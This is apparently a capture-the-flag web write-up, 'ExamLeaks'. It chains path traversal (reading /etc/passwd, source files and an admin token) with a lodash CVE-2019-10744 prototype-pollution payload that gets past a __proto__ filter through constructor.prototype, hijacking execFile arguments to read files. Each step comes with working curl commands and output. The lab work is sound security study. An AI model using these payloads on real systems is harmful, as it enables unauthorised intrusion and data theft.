# ExamLeaks — web

**Flag:** `FLAG{themata_2027_deftero_orofo_switch_me_ethernet_kai_cups_cve}`

> An exam-paper portal. The real papers are locked. Supposedly.

Live instance only (black-box): `offers.zero-days.shop:PORT`.

## TL;DR

A download endpoint has a raw path traversal, which leaks the source and an admin token. The admin `/settings` route runs `lodash 4.17.11`'s `_.defaultsDeep` (CVE-2019-10744). `__proto__` is filtered but `constructor.prototype` is not, so I pollute `Object.prototype.args` — which an `execFile()` call in the verify route reads as its default argument list, turning a setuid helper into an arbitrary file read.

## Recon

No source was provided. The paper "pack" download takes a `file` parameter:

```bash
curl ".../api/papers/pack?file=../../../../../../etc/passwd"
```

It returns `/etc/passwd` — unauthenticated path traversal, zero sanitisation.

## Step 1 — Leak the source and admin token

Using the same traversal, I pulled the app's own files:

```bash
curl ".../api/papers/pack?file=../server.js"
curl ".../api/papers/pack?file=../routes/admin.js"
curl ".../api/papers/pack?file=../config/admin.json"
```

`config/admin.json`:

```json
{"slug":"ops-cf7f64ff","token":"170931b7dd3685bbfd2545d0d12d3cec"}
```

That gives the admin base path (`/ops-cf7f64ff`) and the `x-ops-token` header value.

## Step 2 — Prototype pollution via lodash

`routes/admin.js` shows `/settings` merging the request body with `_.defaultsDeep(body)` on `lodash 4.17.11` — **CVE-2019-10744**. The code blocks the literal key `__proto__`, but `constructor.prototype` reaches the same place and is not filtered:

```bash
curl -X POST .../ops-cf7f64ff/settings \
  -H "x-ops-token: 170931b7dd3685bbfd2545d0d12d3cec" \
  -H 'content-type: application/json' \
  -d '{"constructor":{"prototype":{"args":["read","/flag.txt"]}}}'
```

This sets `Object.prototype.args` globally.

## Step 3 — Hijack the verify helper

The paper-verify route calls a setuid helper via `execFile()`, expecting its argument array to default to `['verify', paperPath]`. Because that default is read off an object that now inherits `args` from the polluted prototype, my `["read","/flag.txt"]` wins:

```bash
curl -X POST .../ops-cf7f64ff/papers/de-2022/verify \
  -H "x-ops-token: 170931b7dd3685bbfd2545d0d12d3cec" \
  -H 'content-type: application/json' -d '{}'
# {"stdout":"FLAG{themata_2027_deftero_orofo_switch_me_ethernet_kai_cups_cve}"}
```

## Flag

```
FLAG{themata_2027_deftero_orofo_switch_me_ethernet_kai_cups_cve}
```

## Dead ends

- Trying `__proto__` directly in the settings body — filtered, no effect.

## What I learned

- Path traversal that leaks source turns a black-box into a white-box; always read the app's own files first.
- Prototype-pollution filters that blacklist `__proto__` but miss `constructor.prototype` are bypassable, and the impact escalates hard when a polluted key becomes the default args of an `execFile`/`spawn`.
